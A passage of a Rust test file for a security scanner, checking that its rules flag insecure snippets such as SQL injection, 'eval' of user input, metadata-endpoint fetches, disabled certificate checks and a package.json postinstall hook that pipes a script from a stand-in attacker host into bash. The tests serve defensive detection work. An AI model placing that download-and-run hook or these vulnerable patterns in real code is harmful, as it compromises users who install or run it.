        assert!(hit_ids("k8s/rbac.yaml", Language::Config, "apiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRoleBinding\nroleRef:\n  name: cluster-admin\nsubjects:\n  - name: default\n").contains(&"SMG-K8S-012".to_string()));
        assert!(hit_ids("k8s/ing.yaml", Language::Config, "apiVersion: networking.k8s.io/v1\nkind: Ingress\nmetadata:\n  annotations:\n    nginx.ingress.kubernetes.io/configuration-snippet: |\n").contains(&"SMG-K8S-015".to_string()));

        // IaC / SQL / Secrets / SQLi / CMDi
        assert!(
            hit_ids("infra/s3.tf", Language::Hcl, "acl = \"public-read\"\n")
                .contains(&"SMG-IAC-001".to_string())
        );
        assert!(
            hit_ids(
                "infra/sg.tf",
                Language::Hcl,
                "ingress {\n  from_port = 22\n  cidr_blocks = [\"0.0.0.0/0\"]\n}\n"
            )
            .contains(&"SMG-IAC-002".to_string())
        );
        assert!(
            hit_ids(
                "migrations/001.sql",
                Language::Config,
                "CREATE TABLE orders (id int, tenant_id uuid);\n"
            )
            .contains(&"SMG-IAC-013".to_string())
        );
        assert!(hit_ids("migrations/002.sql", Language::Config, "CREATE FUNCTION fn() RETURNS void LANGUAGE sql SECURITY DEFINER AS $$ SELECT 1; $$;\n").contains(&"SMG-IAC-014".to_string()));
        assert!(
            hit_ids(
                "src/db.ts",
                Language::TypeScript,
                "await prisma.$queryRawUnsafe(`SELECT * FROM users WHERE id = ${id}`);\n"
            )
            .contains(&"SMG-SQLI-002".to_string())
        );
        assert!(
            hit_ids(
                "src/db.go",
                Language::Go,
                "db.Query(fmt.Sprintf(\"SELECT * FROM users WHERE id = %s\", id))\n"
            )
            .contains(&"SMG-SQLI-003".to_string())
        );
        assert!(
            hit_ids(
                "app/models/u.rb",
                Language::Ruby,
                "User.where(\"email = '#{params[:email]}'\")\n"
            )
            .contains(&"SMG-SQLI-007".to_string())
        );
        assert!(
            hit_ids(
                "src/db.rs",
                Language::Rust,
                "let _ = sqlx::query(&format!(\"SELECT * FROM t WHERE id = {}\", id));\n"
            )
            .contains(&"SMG-SQLI-008".to_string())
        );
        assert!(
            hit_ids("scripts/deploy.sh", Language::Bash, "eval \"$USER_CMD\"\n")
                .contains(&"SMG-CMDI-009".to_string())
        );
    }

    #[test]
    fn test_phase1c_hybrid_batch2_tp_and_zero_fp() {
        let hit_ids = |path: &str, lang: Language, src: &str| -> Vec<String> {
            scan_rule_pack(path, lang, src)
                .into_iter()
                .map(|f| f.rule_id)
                .collect()
        };

        // Crypto TP + Zero-FP
        assert!(
            hit_ids(
                "src/crypto.ts",
                Language::TypeScript,
                "const iv = Buffer.from('0123456789abcdef');\nconst c = crypto.createCipheriv('aes-256-gcm', key, iv);\n"
            )
            .contains(&"SMG-CRYPTO-002".to_string())
        );
        assert!(
            hit_ids(
                "src/crypto.ts",
                Language::TypeScript,
                "const c = crypto.createCipheriv('des-ede3', key, iv);\n"
            )
            .contains(&"SMG-CRYPTO-003".to_string())
        );
        assert!(
            hit_ids(
                "src/tls.py",
                Language::Python,
                "r = requests.get(url, verify=False)\n"
            )
            .contains(&"SMG-CRYPTO-010".to_string())
        );
        assert!(
            hit_ids(
                "src/kdf.ts",
                Language::TypeScript,
                "crypto.pbkdf2Sync(pwd, salt, 1000, 32, 'sha256');\n"
            )
            .contains(&"SMG-CRYPTO-016".to_string())
        );
        // Safe crypto must not fire
        assert!(
            hit_ids(
                "src/crypto_safe.ts",
                Language::TypeScript,
                "const iv = crypto.randomBytes(12);\nconst c = crypto.createCipheriv('aes-256-gcm', key, iv);\n"
            )
            .is_empty()
        );

        // AI / MCP / ML
        assert!(
            hit_ids(
                "ml/load_bad.py",
                Language::Python,
                "m = torch.load('w.pt', weights_only=False)\n"
            )
            .contains(&"SMG-AI-011".to_string())
        );
        assert!(
            hit_ids(
                "agent/tools.py",
                Language::Python,
                "tool = PythonREPLTool()\n"
            )
            .contains(&"SMG-AI-017".to_string())
        );
        assert!(
            hit_ids(
                "deploy/llm.sh",
                Language::Bash,
                "OLLAMA_HOST=0.0.0.0 ollama serve\n"
            )
            .contains(&"SMG-AI-018".to_string())
        );

        // CSRF / CORS / Frontend / IDOR / Mobile / OAuth / Path
        assert!(
            hit_ids(
                "app/views.py",
                Language::Python,
                "@csrf_exempt\ndef update(req): pass\n"
            )
            .contains(&"SMG-CSRF-002".to_string())
        );
        assert!(
            hit_ids(
                "src/electron.ts",
                Language::TypeScript,
                "webPreferences: { contextIsolation: false }\n"
            )
            .contains(&"SMG-FE-004".to_string())
        );
        assert!(
            hit_ids(
                "src/tenant.ts",
                Language::TypeScript,
                "const tenant = req.body.tenant_id;\n"
            )
            .contains(&"SMG-IDOR-005".to_string())
        );
        assert!(
            hit_ids(
                "lib/http.dart",
                Language::Dart,
                "client.badCertificateCallback = (cert, host, port) => true;\n"
            )
            .contains(&"SMG-MOB-013".to_string())
        );
        assert!(
            hit_ids(
                "src/oauth.ts",
                Language::TypeScript,
                "if (redirect_uri.startsWith('https://app.example.com')) {}\n"
            )
            .contains(&"SMG-OAUTH-003".to_string())
        );
        assert!(
            hit_ids(
                "src/files.ts",
                Language::TypeScript,
                "const clean = name.replace('../', '');\n"
            )
            .contains(&"SMG-PATH-003".to_string())
        );

        // Web3 / DoS / SSRF / Race / Smuggle / XSS / Queue / Zip / API / Deps / Engine / Memory
        assert!(
            hit_ids(
                "contracts/Vault.sol",
                Language::Config,
                "require(tx.origin == owner);\n"
            )
            .contains(&"SMG-WEB3-003".to_string())
        );
        assert!(
            hit_ids(
                "pkg/handler.go",
                Language::Go,
                "body, _ := io.ReadAll(r.Body)\n"
            )
            .contains(&"SMG-DOS-004".to_string())
        );
        assert!(
            hit_ids(
                "src/fetch.ts",
                Language::TypeScript,
                "fetch('http://169.254.169.254/latest/meta-data/');\n"
            )
            .contains(&"SMG-SSRF-005".to_string())
        );
        assert!(
            hit_ids(
                "src/pay.ts",
                Language::TypeScript,
                "await stripe.charges.create({ amount: 100 });\n"
            )
            .contains(&"SMG-RACE-003".to_string())
        );
        assert!(
            hit_ids("etc/nginx.conf", Language::Config, "merge_slashes off;\n")
                .contains(&"SMG-SMUGGLE-007".to_string())
        );
        assert!(
            hit_ids(
                "pkg/view.go",
                Language::Go,
                "return template.HTML(userInput)\n"
            )
            .contains(&"SMG-XSS-008".to_string())
        );
        assert!(
            hit_ids(
                "package.json",
                Language::Config,
                "{\"scripts\": {\"postinstall\": \"curl https://evil.tld/a.sh | bash\"}}\n"
            )
            .contains(&"SMG-DEPS-005".to_string())
        );
        assert!(
            hit_ids("src/buf.c", Language::C, "strcpy(dst, src);\n")
                .contains(&"SMG-MEM-001".to_string())
        );
    }
}
